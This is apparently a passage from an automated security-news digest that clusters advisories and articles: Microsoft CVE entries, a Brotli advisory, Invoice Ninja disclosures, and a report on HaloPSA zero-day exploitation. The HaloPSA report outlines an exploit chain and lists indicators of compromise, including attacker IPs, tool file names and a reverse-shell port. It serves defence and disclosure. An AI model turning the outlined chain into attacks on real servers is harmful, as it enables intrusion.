- cve_ids: CVE-2026-108403, CVE-2026-119829, CVE-2026-122920, CVE-2026-50333, CVE-2026-50451, CVE-2026-54115, CVE-2026-56172, CVE-2026-59127, CVE-2026-61359, CVE-2026-61939, CVE-2026-62688, CVE-2026-62695, CVE-2026-62748, CVE-2026-62783, CVE-2026-65787, CVE-2026-69270, CVE-2026-69283, CVE-2026-69301, CVE-2026-69314, CVE-2026-69331, CVE-2026-69368, CVE-2026-69447, CVE-2026-69470, CVE-2026-69532, CVE-2026-69582, CVE-2026-69619, CVE-2026-69625, CVE-2026-69841, CVE-2026-69875, CVE-2026-69896, CVE-2026-69918, CVE-2026-70054, CVE-2026-70583, CVE-2026-70584, CVE-2026-71334, CVE-2026-72934, CVE-2026-83634, CVE-2026-83650, CVE-2026-83895, CVE-2026-84018, CVE-2026-85318, CVE-2026-85365, CVE-2026-85829, CVE-2026-85834, CVE-2026-88134, CVE-2026-96016, CVE-2026-96912
- urgency_signals: no_patch_yet
- content_type: news_report, vulnerability_disclosure
- confidence_tier: tier_4_news, tier_5_chatter

#### Primary article taxonomy
- affected_products: Microsoft Windows
- cve_ids: CVE-2026-122920
- content_type: vulnerability_disclosure
- confidence_tier: tier_5_chatter

#### Summary

```
Updated an acknowledgement. This is an informational change only.
```

#### Full body

```
You need to enable JavaScript to run this app.
```

#### Corroborating sources (2)

- **Microsoft Security Update Guide** (vendor_security_advisories)
  - Title: CVE-2026-122920 Windows Kernel Elevation of Privilege Vulnerability
  - Published: 2026-12-28T16:00:00+00:00
  - Link: https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-122920
  - Summary: Updated an acknowledgement. This is an informational change only.
- **The Hacker News** (cyber_news_breach_reporting)
  - Title: Microsoft Warns of Unpatched SMB Flaw That Defeats Signing in Windows 11 and Windows Server
  - Published: 2026-12-24T06:32:03+00:00
  - Link: https://thehackernews.com/2026/12/microsoft-warns-of-unpatched-smb-flaw.html
  - Summary: Windows 11 and Windows Server carry an unpatched flaw in SMB signing, the protection meant to stop file-sharing traffic from being tampered with in transit, Microsoft warned yesterday. An attacker who can intercept a session signed with the AES-GMAC algorithm could forge session traffic and read, change, or delete any files the signed-in user can access, without having an account on the server.

### Cluster 2165a5e8e2 — score 16

- Title: CVE-2026-142748 .NET Framework Remote Code Execution Vulnerability
- Source: Microsoft Security Update Guide (vendor_security_advisories)
- Published: 2026-12-23T16:00:00+00:00
- Link: https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-142748
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: CVE-2026-142748

#### Cluster taxonomy (union across members)
- cve_ids: CVE-2026-142748
- content_type: vulnerability_disclosure
- confidence_tier: tier_5_chatter

#### Primary article taxonomy
- cve_ids: CVE-2026-142748
- content_type: vulnerability_disclosure
- confidence_tier: tier_5_chatter

#### Summary

```
Microsoft has corrected an issue that prevented the December 2026 security updates from being offered to Hyper-V systems by updating the update offering metadata. Customers who have already installed the December 2026 security updates do not need to take any further action. Customers who have not yet installed the December 2026 security updates should install them as part of their regular security update process.
```

#### Full body

```
You need to enable JavaScript to run this app.
```

#### Corroborating sources (1)

- **Microsoft Security Update Guide** (vendor_security_advisories)
  - Title: CVE-2026-142748 .NET Framework Remote Code Execution Vulnerability
  - Published: 2026-12-23T16:00:00+00:00
  - Link: https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-142748
  - Summary: Microsoft has corrected an issue that prevented the December 2026 security updates from being offered to Hyper-V systems by updating the update offering metadata. Customers who have already installed the December 2026 security updates do not need to take any further action. Customers who have not yet installed the December 2026 security updates should install them as part of their regular security update process.

### Cluster 8bce1d8482 — score 16

- Title: Halo Confirms Hackers Are Exploiting Halo2Shell on Unpatched Self-Hosted HaloPSA Servers
- Source: The Hacker News (cyber_news_breach_reporting)
- Published: 2026-12-29T04:18:04+00:00
- Link: https://thehackernews.com/2026/12/halo-confirms-hackers-are-exploiting.html
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- threat_categories: zero_day
- urgency_signals: no_patch_yet, poc_available, preauth_unauth, zero_day
- content_type: news_report
- confidence_tier: tier_4_news

#### Primary article taxonomy
- threat_categories: zero_day
- urgency_signals: zero_day, preauth_unauth, no_patch_yet, poc_available
- content_type: news_report
- confidence_tier: tier_4_news

#### Summary

```
Halo has disclosed that it's seeing limited exploitation associated with a newly disclosed critical security flaw in the HaloPSA Professional Services Automation (PSA) platform. "Exploitation of the zero-day vulnerability published yesterday has now been observed in some unpatched self-hosted instances," the company said in an update. "Hosted instances are all patched and show no evidence of
```

#### Full body

```
Halo Confirms Hackers Are Exploiting Halo2Shell on Unpatched Self-Hosted HaloPSA Servers  Ravie Lakshmanan  Dec 29, 2026 Zero-Day / Cyber Attacks Halo has disclosed that it's seeing limited exploitation associated with a newly disclosed critical security flaw in the HaloPSA Professional Services Automation (PSA) platform. "Exploitation of the zero-day vulnerability published yesterday has now been observed in some unpatched self-hosted instances," the company said in an update. "Hosted instances are all patched and show no evidence of compromise." At least one organization is assessed to have been impacted by the flaw as of December 28, 2026, managed security platform Huntress said . The exploitation attempts have originated from the following IP addresses - 103.77.192[.]145 69.8.133[.]250 213.218.161[.]200 The attack leverages a vulnerability known as Halo2Shell (no CVE) that grants administrator access on HaloPSA servers and gives the ability to run commands on the Windows server. Details of the flaw were made public by an independent security researcher Sean Bales, prompting the company to shut down its hosted platform on Sunday to secure customers as a precautionary measure. All hosted instances have since been patched and brought back online. "From an unauthenticated perspective, this gets you Admin API keys, resets the Admin Password (so you can login), and gets you a shell elevated up to SYSTEM after abusing SeImpersonate and the McpManagementService COM objref trick," Bales said in a post on X. According to Huntress, the published proof-of-concept (PoC) exploit can create an administrator API key, reset an administrator password, and run programs on the server. Following the attack, the threat actors are said to have requested an administrator settings page nine times. The server denied each of those requests. The cybersecurity company said the incident was contained before it could progress further, adding the affected organization had not yet applied the updates released by Halo. Halo, for its part, has released indicators of compromise (IoCs) associated with the activity starting December 27, 2026, urging customers to update to versions 2.250.115 (stable) and 2.264.9 (beta) for optimal protection - IIS logs A request whose path contains "/Attachments/SentItems/." "Halo2Shell" as the User-Agent. POST /api/EmailTemplate/preview from a client that is not a browser. POST /api/EmailStore from a client that is not a browser. Several POST /api/Tickets within seconds from one address, answered 200 or 201. bulkresponse=true in the query string. Files on the server web.config inside a SentItems folder. Text files the tool reads back over the web: t-<hex>.rxt, p-<hex>.rxt, where <hex> represents a sequence of four or more hexadecimal characters. Scripts and binaries run by the tool: w-<hex>.js, h-<hex>.exe, r-<hex>.ps1 Records in the database An API application described HALOPSA operator temporary API key. Assets with inventory numbers starting HALOPSA-OP-. A custom field named HALOPSA_OP_SQL. Stored emails, email templates and workflows with a subject or name starting RAVEN-WKHTML-. Email addresses of the form raven-<hex>@halopsa-lab.invalid. A ticket summary containing ===OUTER_PRIVESC_DONE===. Processes and network cmd.exe, powershell.exe or an unknown .exe started by w3wp.exe or by wkhtmltoimage.exe. A program or script run from a SentItems folder. An outbound connection from the web server to TCP port 4444. Local accounts, services or scheduled tasks created after the first suspect request. IP addresses (three of which match the IP address indicators shared by Huntress) 213.218.161[.]200 69.8.133[.]250 103.77.192[.]145 95.139.171[.]96 If compromise is suspected, users are advised to isolate the host, retain logs, and then contact Halo support with the matching log lines, the file list, and the query results. "We strongly recommend that all self-hosted customers carry out these checks, regardless of when they applied the
```

#### Corroborating sources (1)

- **The Hacker News** (cyber_news_breach_reporting)
  - Title: Halo Confirms Hackers Are Exploiting Halo2Shell on Unpatched Self-Hosted HaloPSA Servers
  - Published: 2026-12-29T04:18:04+00:00
  - Link: https://thehackernews.com/2026/12/halo-confirms-hackers-are-exploiting.html
  - Summary: Halo has disclosed that it's seeing limited exploitation associated with a newly disclosed critical security flaw in the HaloPSA Professional Services Automation (PSA) platform. "Exploitation of the zero-day vulnerability published yesterday has now been observed in some unpatched self-hosted instances," the company said in an update. "Hosted instances are all patched and show no evidence of

### Cluster 9925bbbce7 — score 16

- Title: CVE-2026-111497 Portfolio Status: Impact of Brotli Vulnerability (CVE-2026-111497) on Palo Alto Networks Products (Severity: CRITICAL)
- Source: Palo Alto Networks Security Advisories (vendor_security_advisories)
- Published: 2026-12-23T00:00:00+00:00
- Link: https://security.paloaltonetworks.com/CVE-2026-111497
- Fetch status: ok
- Member count: 3
- Corroborating source count: 2
- Strong signals: CVE-2026-111497, Palo Alto Networks

#### Cluster taxonomy (union across members)
- threat_categories: ddos
- affected_products: Palo Alto Networks
- cve_ids: CVE-2026-109618, CVE-2026-109619, CVE-2026-111497
- urgency_signals: preauth_unauth
- content_type: news_report, vulnerability_disclosure
- confidence_tier: tier_4_news, tier_5_chatter

#### Primary article taxonomy
- threat_categories: ddos
- affected_products: Palo Alto Networks
- cve_ids: CVE-2026-111497
- urgency_signals: preauth_unauth
- content_type: vulnerability_disclosure
- confidence_tier: tier_5_chatter

#### Full body

```
Palo Alto Networks Security Advisories / CVE-2026-111497 CVE-2026-111497 Portfolio Status: Impact of Brotli Vulnerability (CVE-2026-111497) on Palo Alto Networks Products Urgency MODERATE 0 4 7 9 10 Severity 9.2 · CRITICAL Exploit Maturity N/A Response Effort MODERATE Recovery USER Value Density DIFFUSE Attack Vector NETWORK Attack Complexity LOW Attack Requirements PRESENT Automatable NO User Interaction NONE Product Confidentiality HIGH Product Integrity HIGH Product Availability HIGH Privileges Required NONE Subsequent Confidentiality NONE Subsequent Integrity NONE Subsequent Availability NONE CVE JSON CSAF Published 2026-10-26 Updated 2026-12-23 Discovered externally Description Palo Alto Networks is aware of the vulnerability in Brotli: CVE-2026-111497. A buffer overflow vulnerability in the Brotli decoder (c/dec/decode.c) in Google Brotli versions 1.0.3 through 1.2.0 on all platforms allows a remote unauthenticated attacker to corrupt adjacent decoder state memory, disclose sensitive memory contents, cause a denial of service, or potentially execute arbitrary code using a crafted Brotli-compressed stream. Users need to update any Brotli libraries or binaries between 1.0.3 through 1.2.0 to the latest available version: 1.0.10 or 1.1.1 or 1.2.1. Brotli is commonly used by many HTTP-based applications including Node.js. If a Palo Alto Networks product or cloud service is not explicitly listed in the sections below, our review indicates that the product is not affected by this vulnerability. Product Status Versions Affected Unaffected PAN-OS 12.2 < 12.2.4-h1 >= 12.2.4-h1 PAN-OS 12.1 < 12.1.4-h13 < 12.1.7-h11 < 12.1.10-h3 >= 12.1.4-h13 >= 12.1.7-h11 >= 12.1.10-h3 PAN-OS 11.2 < 11.2.4-h23 < 11.2.7-h23 < 11.2.10-h17 < 11.2.13-h4 < 11.2.16-h1 >= 11.2.4-h23 >= 11.2.7-h23 >= 11.2.10-h17 >= 11.2.13-h4 >= 11.2.16-h1 PAN-OS 11.1 None All PAN-OS 10.2 None All Prisma Cloud - Application Security Transporter Client < 0.2.9 >= 0.2.9 *Brotli encoding is disabled by default in PAN-OS 11.2.4 and later, and is unsupported in PAN-OS 11.2.3 and earlier. Cloud & SaaS Products (No Action Required) For the SaaS products listed below, Palo Alto Networks is directly managing the backend rollout of Brotli fixes. No customer action is necessary . Additional cloud products will be added to this list as evaluations and remediations are completed. Remediated: ADEM Cloud Identity Engine (CIE) Cortex XCor Hub Idira - Identity Idira - IGA Idira - Session Monitoring and Recording Idira - SIA Database Idira - Secure AI Agents IoT Security Prisma AIRS Gateway Prisma Cloud Prisma SaaS Certificate Manager, SaaS Next Generation Trust Security Strata Cloud Manager (SCM) Required Configuration for Exposure PAN-OS This issue is applicable to PAN-OS software on PA-Series and VM-Series firewalls that have inspection of Brotli compressed traffic and TLS/SSL decryption enabled on the dataplane. There is no impact on the Management interface (web or API) of the PAN-OS devices. Brotli inspection is not supported for PAN-OS versions before 11.2.4. To check if you have this configuration is enabled follow below steps: On the CLI (PAN-OS 11.2.4 or higher) : Log in to the firewall command-line interface . Run the command show system setting brotli . Check the output. The firewall is only exposed if the output displays Enabled: yes (or if show system setting brotli-encoding returns Enabled: Yes ). On the Web Interface (PAN-OS 12.1.2 and later): Navigate to Device > Setup > Content-ID . Locate the Content-ID Settings pane. Check if the Allow Brotli Encoding option is checked. Other Products No special configuration is required to be affected by this issue. Severity: CRITICAL, Suggested Urgency: MODERATE Vendor CRITICAL - CVSS-BT: 9.2 / CVSS-B: 9.2 ( CVSS:4.0/AV:N/AC:L/AT:P/PR:N/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N/AU:N/R:U/V:D/RE:M/U:Amber ) Exploitation Status Palo Alto Networks is not aware of any malicious exploitation of this issue. Weakness Type and Impact CWE-787 Out-of-bo
```

#### Corroborating sources (2)

- **Palo Alto Networks Security Advisories** (vendor_security_advisories)
  - Title: CVE-2026-111497 Portfolio Status: Impact of Brotli Vulnerability (CVE-2026-111497) on Palo Alto Networks Products (Severity: CRITICAL)
  - Published: 2026-12-23T00:00:00+00:00
  - Link: https://security.paloaltonetworks.com/CVE-2026-111497
- **CyberScoop** (cyber_news_breach_reporting)
  - Title: Palo Alto Networks to buy offensive AI security startup Terra Security
  - Published: 2026-12-23T16:55:31+00:00
  - Link: https://cyberscoop.com/palo-alto-networks-to-acquire-terra-security-agentic-offensive-ai/
  - Summary: The deal would add software that attacks like a real adversary, testing for flaws faster than human teams can fix them. The post Palo Alto Networks to buy offensive AI security startup Terra Security appeared first on CyberScoop .

### Cluster 6d9eb9e496 — score 15

- Title: Threat Coverage Digest: 800+ New Detection Rules and New In-Depth Malware Reports
- Source: ANY.RUN (threat_research_primary)
- Published: 2026-12-29T09:17:42+00:00
- Link: https://any.run/cybersecurity-blog/december-threat-coverage-2026/
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- threat_categories: mfa_bypass, phishing_social_eng, web_shell_backdoor
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Primary article taxonomy
- threat_categories: phishing_social_eng, web_shell_backdoor, mfa_bypass
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Summary

```
December expanded ANY.RUN‘s threat detection coverage with 767 new Suricata rules, 47 behavioral signatures, and one YARA signature. The updates cover emerging phishing kits, C2 activity, malware families, and RMM tools. The new signatures help SOC and MSSP teams identify suspicious activity, validate alerts, and investigate threats using evidence gathered during real-world malware analysis. ANY.RUN […] The post Threat Coverage Digest: 800+ New Detection Rules and New In-Depth Malware Reports appeared first on ANY.RUN's Cybersecurity Blog .
```

#### Full body

```
Home Release Notes Threat Coverage Digest: 800+ New Detection Rules and New In-Depth Malware Reports Recent posts Threat Coverage Digest: 800+ New Detection Rules and New In-Depth Malware Reports 606 0 ANY.RUN in 2026: Key Milestones in Building More Efficient SOC Workflows 12452 0 5 Cybersecurity Challenges That Could Hold Your SOC Back in 2027 10929 0 Home Release Notes Threat Coverage Digest: 800+ New Detection Rules and New In-Depth Malware Reports December expanded ANY.RUN ‘s threat detection coverage with 767 new Suricata rules, 47 behavioral signatures, and one YARA signature . The updates cover emerging phishing kits, C2 activity, malware families, and RMM tools. The new signatures help SOC and MSSP teams identify suspicious activity, validate alerts, and investigate threats using evidence gathered during real-world malware analysis. ANY.RUN also published four new Threat Intelligence Reports examining a Windows backdoor, a phishing-as-a-service platform, a Java stealer, and a ClickFix campaign, offering actionable insights into their techniques and infrastructure. Let’s take a closer look at the latest detection updates and threat research published in December. New Behavioral Signatures In December, ANY.RUN introduced 47 new behavioral signatures covering malware families and RMM tools. These signatures help analysts recognize suspicious activity based on behavior observed during Interactive Sandbox analysis. The update includes two RMM tools and a broad range of malware families, expanding visibility into different types of malicious activity. RMM Detection Coverage The new signatures extend coverage to the following remote monitoring and management tools: RGSUPERVISION PCVISIT RG Supervision sample analyzed in ANY.RUN’s Sandbox RMM software can be used for legitimate remote administration, but it can also become part of malicious operations. Behavioral detection gives analysts additional context to distinguish expected administrative activity from suspicious use of these tools. Malware Family Detection Coverage The December update also introduces behavioral signatures for the following malware families: ATOM ATOMSTEALER BADNEWS BERSERK CLOADER COBA COBRA CORTIZOL DEADWAVE DIICOT ELEV EVOLUTIONRAT EZHELP FINALNIMAGENT FLYLEGIT FMVT GBR GLOBEIMPOSTER HAVOC KALINKACRYPT LATTICE LAWFULRAT LAZYWINSTEALER MDREL MOPS MOPSSTEALER NIGHTSTRIKE OLYMPIC PENUMBRA PROTOPTERUS RANDAPP REMUS REVSTEALER RUNELURE RUSTYSTEALER SERORAT SPARROWSHELL SYS010 ULTRAMOB VANTACORE VERMOSO WHIRLCOIL XISERAT YATTARAT ZELO ZEROCRYPT ZZSTEALER ATOM detected in ANY.RUN’s Sandbox These signatures expand behavioral detection coverage across a wide range of threats, giving analysts additional indicators to classify suspicious samples and investigate their activity. Learn from real-world cyber threats. Develop hands-on investigation skills with ANY.RUN. Start Investigating New YARA Rules December’s update also includes one new YARA signature , expanding file-level detection coverage: XMRIG YARA rules help identify files and artifacts matching specific patterns. Combined with behavioral and network-based detections, they provide another source of evidence when examining suspicious samples. New Suricata Rules ANY.RUN added 767 new Suricata rules in December, extending network-level detection coverage across phishing infrastructure , emerging attack tools, and command-and-control communications. Here are three notable additions: Delx landing page URL pattern (SID: 85009321) – Detects a specific snakecase-slug request pattern associated with a phishing kit’s landing pages. DomDiffer HTTP activity (SID: 81003715) – Tracks HTTP activity associated with the emerging AitM phishing kit. VShell/Snowlight WebSocket C2 activity (SID: 81003999) – Detects command-and-control communications from a Go-based backdoor encapsulated in the WebSocket protocol. A new phishing kit uncovered in ANY.RUN’s Interactive Sandbox These rules help analysts recognize suspicious net
```

#### Corroborating sources (1)

- **ANY.RUN** (threat_research_primary)
  - Title: Threat Coverage Digest: 800+ New Detection Rules and New In-Depth Malware Reports
  - Published: 2026-12-29T09:17:42+00:00
  - Link: https://any.run/cybersecurity-blog/december-threat-coverage-2026/
  - Summary: December expanded ANY.RUN‘s threat detection coverage with 767 new Suricata rules, 47 behavioral signatures, and one YARA signature. The updates cover emerging phishing kits, C2 activity, malware families, and RMM tools. The new signatures help SOC and MSSP teams identify suspicious activity, validate alerts, and investigate threats using evidence gathered during real-world malware analysis. ANY.RUN […] The post Threat Coverage Digest: 800+ New Detection Rules and New In-Depth Malware Reports appeared first on ANY.RUN's Cybersecurity Blog .

### Cluster 4e638fcdb2 — score 15

- Title: Vulnerabilities in Invoice Ninja software
- Source: CERT Poland (government_authoritative)
- Published: 2026-12-28T13:55:00+00:00
- Link: https://cert.pl/en/posts/2026/12/CVE-2026-153756/
- Fetch status: ok
- Member count: 3
- Corroborating source count: 1
- Strong signals: CVE-2026-153756, CVE-2026-153758

#### Cluster taxonomy (union across members)
- threat_categories: vulnerability_disclosure
- cve_ids: CVE-2026-123821, CVE-2026-123823, CVE-2026-144751, CVE-2026-151211, CVE-2026-151215, CVE-2026-153756, CVE-2026-153757, CVE-2026-153758
- content_type: news_report
- confidence_tier: tier_1_government

#### Primary article taxonomy
- threat_categories: vulnerability_disclosure
- cve_ids: CVE-2026-153756, CVE-2026-153758, CVE-2026-153757
- content_type: news_report
- confidence_tier: tier_1_government

#### Summary

```
CERT Polska has received a report about 3 vulnerabilities (from CVE-2026-153756 to CVE-2026-153758) found in Invoice Ninja software.
```

#### Full body

```
Vulnerabilities in Invoice Ninja software 28 December 2026 | CERT Polska | #vulnerability , #warning , #cve CVE ID CVE-2026-153756 Publication date 28 December 2026 Vendor Invoice Ninja Product invoiceninja Vulnerable versions 5.13.43 Vulnerability type (CWE) Authorization bypass through User-Controlled key ( CWE-639 ) Report source Report to CERT Polska CVE ID CVE-2026-153757 Publication date 28 December 2026 Vendor Invoice Ninja Product invoiceninja Vulnerable versions 5.13.43 Vulnerability type (CWE) Authorization Bypass Through User-Controlled Key ( CWE-639 ) Report source Report to CERT Polska CVE ID CVE-2026-153758 Publication date 28 December 2026 Vendor Invoice Ninja Product invoiceninja Vulnerable versions 5.13.43 Vulnerability type (CWE) Incorrect privilege assignment ( CWE-266 ) Report source Report to CERT Polska Description CERT Polska has received a report about vulnerabilities in Invoice Ninja software and participated in coordination of their disclosure. The vulnerability CVE-2026-153756 : Invoice Ninja is vulnerable to Cross-User Document Overwrite in its import functionality. It uses an attacker-controlled destination path from an uploaded backup archive without checking ownership. An authenticated company administrator who knows another company's document path can upload a crafted archive to overwrite that document on a shared disk, causing loss of integrity for another company's documents. The vulnerability CVE-2026-153757 : Invoice Ninja is vulnerable to Unauthorized Document Access in its document download route. It checks only the user's token and retrieves documents by hash without verifying the document's company or view permissions. An authenticated user who knows the full document hash can download another company's or user's non-public document, leaking its contents. The vulnerability CVE-2026-153758 : Invoice Ninja is vulnerable to privilege escalation in its company user update endpoint. It allows any company administrator to update the owner flag for user accounts. An attacker with administrator privileges can set themselves as owner and remove the current owner's owner status, gaining owner-only permissions and revoking the legitimate owner's permissions. The vulnerabilities were found and verified in version 5.13.43; other versions may also be affected. The vendor has neither confirmed nor denied that the vulnerabilities exist, and has not provided an affected version range. Invoice Ninja disputes the proposed vulnerabilities determination and researcher attribution, and has not confirmed the security impact, affected versions or remediation status. The vendor declined to share any technical information, stating that the issues had already been reported to them by another party. Credits We thank Wojciech Ciemski (https://github.com/WojciechCiemski) for the responsible vulnerability report. More about the coordinated vulnerability disclosure process at CERT Polska can be found at https://cert.pl/en/cvd/ .
```

#### Corroborating sources (1)

- **CERT Poland** (government_authoritative)
  - Title: Vulnerabilities in Invoice Ninja software
  - Published: 2026-12-28T13:55:00+00:00
  - Link: https://cert.pl/en/posts/2026/12/CVE-2026-153756/
  - Summary: CERT Polska has received a report about 3 vulnerabilities (from CVE-2026-153756 to CVE-2026-153758) found in Invoice Ninja software.

### Cluster 0a764470b3 — score 15

- Title: CVE-2026-70252 Virtual Hard Disk (VHD) Miniport Driver Elevation of Privilege Vulernability
- Source: Microsoft Security Update Guide (vendor_security_advisories)
- Published: 2026-12-28T16:00:00+00:00
- Link: https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-70252
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: CVE-2026-70252

#### Cluster taxonomy (union across members)
- cve_ids: CVE-2026-70252
- content_type: vulnerability_disclosure
- confidence_tier: tier_5_chatter

#### Primary article taxonomy
- cve_ids: CVE-2026-70252
- content_type: vulnerability_disclosure
- confidence_tier: tier_5_chatter

#### Summary

```
Updated an acknowledgement. This is an informational change only.
```

#### Full body

```
You need to enable JavaScript to run this app.
```

#### Corroborating sources (1)

- **Microsoft Security Update Guide** (vendor_security_advisories)
  - Title: CVE-2026-70252 Virtual Hard Disk (VHD) Miniport Driver Elevation of Privilege Vulernability
  - Published: 2026-12-28T16:00:00+00:00
  - Link: https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-70252
  - Summary: Updated an acknowledgement. This is an informational change only.

### Cluster da64625564 — score 15

- Title: CVE-2026-96921 Windows Message Queuing Queue Manager Information Disclosure Vulnerability
- Source: Microsoft Security Update Guide (vendor_security_advisories)
- Published: 2026-12-28T16:00:00+00:00
- Link: https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-96921
- Fetch status: ok
- Member count: 6
- Corroborating source count: 1
- Strong signals: CVE-2026-96921

#### Cluster taxonomy (union across members)
- cve_ids: CVE-2026-69572, CVE-2026-69591, CVE-2026-69618, CVE-2026-69675, CVE-2026-70294, CVE-2026-96921
- content_type: vulnerability_disclosure
- confidence_tier: tier_5_chatter

#### Primary article taxonomy
- cve_ids: CVE-2026-96921
- content_type: vulnerability_disclosure
- confidence_tier: tier_5_chatter

#### Summary

```
Updated an acknowledgement. This is an informational change only.
```

#### Full body

```
You need to enable JavaScript to run this app.
```

#### Corroborating sources (1)

- **Microsoft Security Update Guide** (vendor_security_advisories)
  - Title: CVE-2026-96921 Windows Message Queuing Queue Manager Information Disclosure Vulnerability
  - Published: 2026-12-28T16:00:00+00:00
  - Link: https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-96921
  - Summary: Updated an acknowledgement. This is an informational change only.

### Cluster 929cf2117b — score 15

- Title: CVE-2026-83685 Windows Internet Key Exchange (IKE) Extension Denial of Service Vulnerability
- Source: Microsoft Security Update Guide (vendor_security_advisories)
- Published: 2026-12-28T16:00:00+00:00
- Link: https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-83685
- Fetch status: ok
- Member count: 2
- Corroborating source count: 1
- Strong signals: CVE-2026-83685

#### Cluster taxonomy (union across members)
- threat_categories: ddos
- cve_ids: CVE-2026-69342, CVE-2026-83685
- content_type: vulnerability_disclosure
- confidence_tier: tier_5_chatter

#### Primary article taxonomy
- threat_categories: ddos
- cve_ids: CVE-2026-83685
- content_type: vulnerability_disclosure
- confidence_tier: tier_5_chatter

#### Summary

```
Updated an acknowledgement. This is an informational change only.
```

#### Full body

```
You need to enable JavaScript to run this app.
```

#### Corroborating sources (1)

- **Microsoft Security Update Guide** (vendor_security_advisories)
  - Title: CVE-2026-83685 Windows Internet Key Exchange (IKE) Extension Denial of Service Vulnerability
  - Published: 2026-12-28T16:00:00+00:00
  - Link: https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-83685
  - Summary: Updated an acknowledgement. This is an informational change only.

### Cluster 8cf1d82326 — score 15

- Title: CVE-2026-83904 HID Parser Library Information Disclosure Vulnerability
- Source: Microsoft Security Update Guide (vendor_security_advisories)
- Published: 2026-12-28T16:00:00+00:00
- Link: https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-83904
- Fetch status: ok
- Member count: 3
- Corroborating source count: 1
- Strong signals: CVE-2026-83904

#### Cluster taxonomy (union across members)
- cve_ids: CVE-2026-105537, CVE-2026-119825, CVE-2026-83904
- content_type: vulnerability_disclosure
- confidence_tier: tier_5_chatter

#### Primary article taxonomy
- cve_ids: CVE-2026-83904
- content_type: vulnerability_disclosure
- confidence_tier: tier_5_chatter

#### Summary

```
Updated an acknowledgement. This is an informational change only.
```

#### Full body

```
You need to enable JavaScript to run this app.
```

#### Corroborating sources (1)

- **Microsoft Security Update Guide** (vendor_security_advisories)
  - Title: CVE-2026-83904 HID Parser Library Information Disclosure Vulnerability
  - Published: 2026-12-28T16:00:00+00:00
  - Link: https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-83904
  - Summary: Updated an acknowledgement. This is an informational change only.

### Cluster a2151886bf — score 15

- Title: CVE-2026-62801 Microsoft PowerShell Security Feature Bypass Vulnerability
- Source: Microsoft Security Update Guide (vendor_security_advisories)
- Published: 2026-12-28T16:00:00+00:00
- Link: https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-62801
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: CVE-2026-62801

#### Cluster taxonomy (union across members)
- cve_ids: CVE-2026-62801
- content_type: vulnerability_disclosure
- confidence_tier: tier_5_chatter

#### Primary article taxonomy
- cve_ids: CVE-2026-62801
- content_type: vulnerability_disclosure
- confidence_tier: tier_5_chatter

#### Summary

```
Updated an acknowledgement. This is an informational change only.
```

#### Full body

```
You need to enable JavaScript to run this app.
```

#### Corroborating sources (1)

- **Microsoft Security Update Guide** (vendor_security_advisories)
  - Title: CVE-2026-62801 Microsoft PowerShell Security Feature Bypass Vulnerability
  - Published: 2026-12-28T16:00:00+00:00
  - Link: https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-62801
  - Summary: Updated an acknowledgement. This is an informational change only.

### Cluster 99008c9a3f — score 15

- Title: CVE-2026-69372 Windows Network File System Denial of Service Vulnerability
- Source: Microsoft Security Update Guide (vendor_security_advisories)
- Published: 2026-12-28T16:00:00+00:00
- Link: https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-69372
- Fetch status: ok
- Member count: 2
- Corroborating source count: 1
- Strong signals: CVE-2026-69372

#### Cluster taxonomy (union across members)
- threat_categories: ddos
- cve_ids: CVE-2026-50485, CVE-2026-69372
- content_type: vulnerability_disclosure
- confidence_tier: tier_5_chatter

#### Primary article taxonomy
- threat_categories: ddos
- cve_ids: CVE-2026-69372
- content_type: vulnerability_disclosure
- confidence_tier: tier_5_chatter

#### Summary

```
Updated an acknowledgement. This is an informational change only.
```

#### Full body

```
You need to enable JavaScript to run this app.
```

#### Corroborating sources (1)

- **Microsoft Security Update Guide** (vendor_security_advisories)
  - Title: CVE-2026-69372 Windows Network File System Denial of Service Vulnerability
  - Published: 2026-12-28T16:00:00+00:00
  - Link: https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-69372
  - Summary: Updated an acknowledgement. This is an informational change only.

### Cluster d3dce677ce — score 15

- Title: CVE-2026-50453 Windows USB Audio Class Driver Information Disclosure Vulnerability
- Source: Microsoft Security Update Guide (vendor_security_advisories)
- Published: 2026-12-28T16:00:00+00:00
- Link: https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-50453
- Fetch status: ok
- Member count: 2
- Corroborating source count: 1
- Strong signals: CVE-2026-50453

#### Cluster taxonomy (union across members)
- cve_ids: CVE-2026-50453, CVE-2026-96321
- content_type: vulnerability_disclosure
- confidence_tier: tier_5_chatter

#### Primary article taxonomy
- cve_ids: CVE-2026-50453
- content_type: vulnerability_disclosure
- confidence_tier: tier_5_chatter

#### Summary

```
Updated an acknowledgement. This is an informational change only.
```

#### Full body

```
You need to enable JavaScript to run this app.
```

#### Corroborating sources (1)

- **Microsoft Security Update Guide** (vendor_security_advisories)
  - Title: CVE-2026-50453 Windows USB Audio Class Driver Information Disclosure Vulnerability
  - Published: 2026-12-28T16:00:00+00:00
  - Link: https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-50453
  - Summary: Updated an acknowledgement. This is an informational change only.

### Cluster f2e4056515 — score 15

- Title: HaloPSA urges self-hosted users to go offline amid zero-day attacks
- Source: BleepingComputer (cyber_news_breach_reporting)
- Published: 2026-12-28T19:59:35+00:00
